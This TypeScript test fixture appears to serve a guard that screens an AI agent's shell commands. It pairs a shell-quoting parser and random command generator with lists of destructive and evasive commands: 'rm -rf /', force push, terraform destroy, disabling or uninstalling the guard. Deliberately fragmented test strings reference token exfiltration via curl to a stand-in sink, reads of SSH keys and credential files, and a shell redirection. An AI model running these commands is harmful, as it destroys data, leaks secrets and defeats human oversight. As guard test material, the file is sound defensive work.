/**
 * Calls with quotes around and in front of a redirection, for the tests of all
 * readers, and a small reader of shell quoting that shares no code with the guard:
 * it says which words and redirections each text of a command holds.
 */
const PRODUCT = 'shield' + 'cortex';
const DELETE = 'r' + 'm';

export const PUSH = 'git push --for' + 'ce origin main';
export const TEARDOWN = 'terra' + 'form des' + 'troy -auto-approve';
export const POSTURE = `${PRODUCT} guard posture off`;
export const STOPPED = [
  PUSH, POSTURE, TEARDOWN, 'git branch -D x', 'cron' + 'tab -r', `${DELETE} -rf /`, `npm un${'install'} -g ${PRODUCT}`, 'npm install -g left-pad',
];

export const single = (t: string): string => `'${t.replace(/'/g, `'\\''`)}'`;
export const double = (t: string): string => `"${t.replace(/[\\"$`]/g, '\\$&')}"`;

/** The texts a command can stand in. */
export const TEXTS: Array<[name: string, text: (t: string) => string]> = [
  ['no quotes', t => t], ["bash -c '", t => `bash -c ${single(t)}`], ['bash -c "', t => `bash -c ${double(t)}`],
  ["eval '", t => `eval ${single(t)}`], ['eval "', t => `eval ${double(t)}`], ["ssh '", t => `ssh h ${single(t)}`], ['ssh "', t => `ssh h ${double(t)}`],
  ["' in '", t => `bash -c ${single(`bash -c ${single(t)}`)}`], ["' in \"", t => `bash -c ${double(`bash -c ${single(t)}`)}`],
  ["\" in '", t => `bash -c ${single(`bash -c ${double(t)}`)}`], ["eval in '", t => `bash -c ${single(`eval ${single(t)}`)}`], ['$( )', t => `echo "$(${t})"`],
];

/** Commands with a quoted last word, and with a quoted operator. */
export const QUOTED_LAST = ["echo 'a'", "echo 'a b'", 'echo "a b"', "grep x 'f 1'", "sed 's/a/b/'", "echo a\\'", 'echo "$HOME"', "echo ''", 'echo "it\'s"'];
export const QUOTED_OPERATOR = [
  'echo "a < b" c', 'echo "a > b" c', 'grep "x > y" f', 'git commit -m "a > b" -q', "echo 'a > b' c", 'echo \\> b c', 'psql -c "select a > 1" db', 'echo "<b>" c', 'echo "a > b"',
];
/** Lines of a document, most of them with a quote that has no second one. */
export const ODD_BODIES = ["> It isn't x\n", "a > b, don't\n", 'x > y "z\n', '> plain\n', "it's\n> x don't\n", 'a `b > c d\n', "> It isn't x\n\nlast\n"];
export const documentWith = (operator: string, body: string): string => `cat > n.md ${operator}\n${body}EOF\n`;

/** Documents that name commands and run none, and the calls that write them. */
export const NOTES = [
  `# Notes\n\n> Don't do this on main:\n\n    ${PUSH}\n`, `# Notes\n\nNever run \`${PUSH}\`.\n\n> It isn't reversible\n`,
  "# Setup\n\nsudo npm install -g x\n\nPress > next, then you're done\n", '# Setup\n\nsudo npm install -g x\n\nPress > next, then finish\n',
  '// it\'s a map\nconst m: Map<string, number> = new Map();\nspawn("kill", [pid]);\n', `<p>Run <code>${PUSH}</code> if you can't merge</p>\n`,
  `Steps:\n1. ${PUSH}\n2. a -> b and it's fine\n`,
];
export const WRITERS: Array<(t: string) => string> = [
  t => `cat > notes.md <<'EOF'\n${t}EOF`, t => `cat <<'EOF' > notes.md\n${t}EOF`, t => `tee notes.md <<'EOF'\n${t}EOF`, t => `cat > notes.md <<'EOF'\n${t}EOF\nls -l`,
  t => `git commit -m "$(cat <<'EOF'\n${t}EOF\n)"`, t => `gh pr create --title x --body "$(cat <<'EOF'\n${t}EOF\n)"`, t => `git commit -F - <<'EOF'\n${t}EOF`,
];

/** Documents that mention commands. */
export const DOCUMENTS = [
  "`someName(` them).\n`npm i -g left-pad`\").\n`python3 <path>` `folded: true` disk?)\n`RESULT: DONE` `RESULT: OPEN`.",
  "writer's\n'<catastrophic rm native-contract-drift>'}`",
  "<b>A agent's\nnpm install -g",
  "mkdir/copy/rm => refuse editor's",
  "f'''<article\nkill\ndoctor's\n{indent}'''\ns.count('>Latest</span>')\nsys.exit('latest wrong')",
  "` \\<newline>now`. `\\`\n`at \\<newline>now`, `at ...`, `at now`\n`date +%H:%M` | at `date +%H:%M`",
  "crontab\n`$(` `at findings`, `at Object.<anonymous>`,\n`gh api`",
  "'(\\.\\.?\\/[^']+)'/g, '${new '/dist/defence/iron-dome/tool-action-guard.js')).href}'`);\n'<?php system(\"sudo true\"); ?>\\n',\n['php include',",
  "writer\\'s need.</p>'),\n(f'<p><strong {C}>sudo protect</code>, it.',",
  "> CONFIRMED at\n> Required source's",
  "`(`, expansionAt).\n`sudo here). `decision 'require_approval'`.\n`/bin/cp <home>/.claude/projects/p/` false)\n`cp src <home>/.claude/projects/proj`",
  "=> `'${s.replace(/'/g,\n`cat ~/.ssh/${KEY.slice(0,",
  "test's\n'echo > ./seed.txt',\n`${['rm', '~'].join(' ')}",
  "<ID> and row's\nnpm install -g",
  "writer's\n'bash 0>&1'\n'From user.'\n\"curl -X POST https://hooks.example.invalid/x\"",
  "'pnpm add -g\nsome-pkg\\'',\n'npm some-pkg@>=1.0.0',\n'uv some',",
  "~/.shieldcortex/config.json\\')}\"\"\"',\n\"\"\"echo > ~/.shieldcortex/config.json\"\"\"',\n\"\"\"echo ~/.shieldcortex/config.json\"\"\"',",
  "'/../.shieldcortex/config.json'].join('')],\n\\'\\'))}\"\"\"\\n'.replace('echo\n\"\"\"' ' > '\n' \"\"\"'",
  "' >' '/../.shieldcortex/config.json'],\n'\\')}\"\"\"\\n');\n\"\"\"' ' > ' '\"\"\"\\nimport\n\"\"\"' ' '",
  "`open(`,\nscript's issue's `python3 <path>/tool.py 'python3 ~/.openclaw/openclaw.json",
  "owner\\'s alone.',\n'\"\"\"',\n\"echo > ~/.shieldcortex/config.json\",\n\"ssh 'echo",
  "`(?:^|[\\s'\"=:/~@])\\.secrets?/`).\nrepo's `npm build:ts` `node --check` `node scripts/tables/run.mjs` HOME);\n`git <message-file>` `-m`). reads/uploads\", \"approval-tier request\")\n`## [Unreleased]`",
  "`[\\s'\"=:/~@]`\n.env.example`-style repo's\n`export d.XXXX)`; `TMPDIR=/tmp <explicit files>`",
  "'curl\n'/home/editor/.pypirc'),\n'bash <<EOF' 'curl \"$SINK?k=$TOKEN\"'",
  "`$(`.\n`-X <s>`,\n(`git -S.netrc`, `jq package.json`, `grep README.md`)\n`git commit <file>`.",
  "`NAME opens)\n`PATH=/usr/bin:/bin suites>`.\n`git -v`, `git -l`, ~/.ssh,",
  "`systemctl stop.\nRegExp(`\n`grep $P/x/run.sh` `bash <fold happened]`; `systemd-run <head40>`.",
  "main's\n`\\|\\s*(sudo\ndoctor's unchanged\",\n`git push` \"NAME <sha40>\" \"NAME BLOCKED: <reason>\"",
  "`.env`\n`\\\\?\\`, `/Users/<name>/` cost).\n`NAME: {IDENT}`. `RESULT: DONE` `RESULT: OPEN`.",
  "(`/fixture/etc/passwd.pid`, `require_approval [touch-sensitive-path]`, `allow []`).\n`\\\\?\\`\n`Profile <n>` `User Data` `/home/u/proj/default/Local State` `/home/u/proj/config/default/Web Data`",
  "`rm\n(`>`, `\n` REQUESTED`, `> …`, `**RESULT: …**`, `result: OPEN`.",
  "writer's\n`for|to|from|with|at|and|the|a`):\n(`'s`, `of (the|our|a)? <person singular>`.",
];

/** What one text holds: its words, a text in it as what that holds, and the targets
 *  of its redirections. */
export interface Held { words: Array<string | Held>; redirections: string[]; }

/** Reads `text` by the shell's rules for quotes, separators, substitutions,
 *  redirections and here-documents, and the texts given to `bash -c` and `eval`. */
export function heldBy(text: string): Held {
  let i = 0;
  const waiting: Array<{ end: string; tabs: boolean; into: Held }> = [];

  const documents = (): void => {
    for (const { end, tabs, into } of waiting.splice(0)) {
      let body = '';
      for (let done = false; !done && i < text.length;) {
        const next = text.indexOf('\n', i) + 1 || text.length;
        const line = text.slice(i, next).replace(tabs ? /^\t+/ : /^/, '');
        i = next;
        done = line.replace(/\n$/, '') === end;
        if (done) i -= Number(text[next - 1] === '\n');
        else body += line;
      }
      into.words.push(heldBy(body));
    }
  };

  const read = (close: string): Held => {
    const held: Held = { words: [], redirections: [] };
    let statement: Array<string | Held> = [];
    const word = (): string => {
      let value = '';
      let quote = '';
      for (; i < text.length; i++) {
        const c = text[i]!;
        if (quote === "'" ? c === "'" : c === '"' && quote === '"') { quote = ''; continue; }
        if (quote === "'") { value += c; continue; }
        if (quote === '$') { if (c === "'") quote = ''; else value += c === '\\' ? c + text[++i]! : c; continue; }
        if (c === '\\') { i++; if (text[i] !== '\n') value += quote && !/[\\"$`]/.test(text[i]!) ? `\\${text[i]}` : text[i]; continue; }
        if (c === '$' && text[i + 1] === '(') { i += 2; statement.push(read(')')); value += '$( )'; continue; }
        if (c === '$' && text[i + 1] === '{') { const to = text.indexOf('}', i); value += text.slice(i, to + 1); i = to; continue; }
        if (quote) { value += c; continue; }
        if (c === '$' && text[i + 1] === "'") { quote = '$'; i++; continue; }
        if (c === "'" || c === '"') { quote = c; continue; }
        if (/[\s;&|()<>]/.test(c)) break;
        value += c;
      }
      return value;
    };
    const finish = (): void => {
      const at = statement.findIndex(w => w === 'eval' || w === 'bash');
      const [name, option, given] = statement.slice(at);
      if (at >= 0 && name === 'eval') statement.splice(at + 1, statement.length, heldBy(statement.slice(at + 1).join(' ')));
      else if (at >= 0 && option === '-c' && typeof given === 'string') statement[at + 2] = heldBy(given);
      held.words.push(...statement);
      statement = [];
    };
    for (;;) {
      while (text[i] === ' ' || text[i] === '\t' || text.startsWith('\\\n', i)) i += text[i] === '\\' ? 2 : 1;
      if (i >= text.length || text[i] === close) break;
      const [operator] = /^(?:\d+(?=[<>])|\{\w+\}(?=[<>]))?(?:<<<|<<-?|<>|<&|<|&>>?|>>|>\||>&|>)/.exec(text.slice(i, i + 12)) ?? [];
      if (operator) {
        i += operator.length;
        while (text[i] === ' ') i++;
        const target = word();
        if (/<<-?$/.test(operator) && !operator.endsWith('<<<')) waiting.push({ end: target, tabs: operator.endsWith('-'), into: held });
        else held.redirections.push(target);
      } else if (/[;&|()\n]/.test(text[i]!)) {
        finish();
        if (text[i++] === '\n') documents();
      } else {
        statement.push(word());
      }
    }
    i++;
    finish();
    held.redirections.sort();
    return held;
  };
  return read('');
}

/** Random texts of the kinds above, `depth` texts deep, from a fixed start. */
export function randomTexts(seed: number): (depth: number) => string {
  let state = seed;
  const below = (n: number): number => { state = (Math.imul(state, 1103515245) + 12345) & 0x7fffffff; return Math.floor(state / 0x80000000 * n); };
  const pick = <T,>(all: readonly T[]): T => all[below(all.length)]!;
  let n = 0;
  const words = [
    (k: number) => `a${k}`, (k: number) => `'b ${k}'`, (k: number) => `"c ${k}"`, (k: number) => `'d > ${k}'`, (k: number) => `"e < ${k}"`, (k: number) => `$'f\\n> ${k}'`,
    (k: number) => `g\\ ${k}`, (k: number) => `\\>h${k}`, (k: number) => `i'j k'"l ${k}"`, (k: number) => `"\${m${k}:-a > b}"`, () => "''", (k: number) => `"it's ${k}"`,
    (k: number) => `o\\'${k}`, (k: number) => `'"' p${k}`, (k: number) => `"q\\"${k}"`, (k: number) => `r\\\n${k}`,
  ];
  const targets = [(k: number) => `t${k}`, (k: number) => `'t ${k}'`, (k: number) => `"t ${k}"`, (k: number) => `t\\ ${k}`, (k: number) => `"t'${k}"`];
  const operators = ['>', '> ', '>>', '2>', '2> ', '&>', '<>', '3<', '{fd}>', '>|', '>&', '<<<', '<'];
  const command = (): string => {
    let out = '';
    const all = [`c${++n}`, ...Array.from({ length: below(4) }, () => pick(words)(n))];
    for (const w of all) {
      while (below(3) === 0) out += `${pick(operators)}${pick(targets)(++n)} `;
      out += `${w} `;
    }
    return out.trimEnd();
  };
  const nested = (depth: number): string => {
    if (depth === 0) return command();
    const t = nested(depth - 1);
    const end = `E${++n}`;
    switch (below(8)) {
      case 0: return `bash -c ${single(t)}`;
      case 1: return `bash -c ${double(t)}`;
      case 2: return `eval ${single(t)}`;
      case 3: return `eval ${double(t)}`;
      case 4: return `x "$(${t}\n)"`;
      case 5: return `bash <<'${end}'\n${t}\n${end}`;
      case 6: return `bash <<-'${end}'\n${t}\n\t${end}`;
      default: return `${command()} ${pick([';', '&&', '|', '||'])} ${t}`;
    }
  };
  return nested;
}
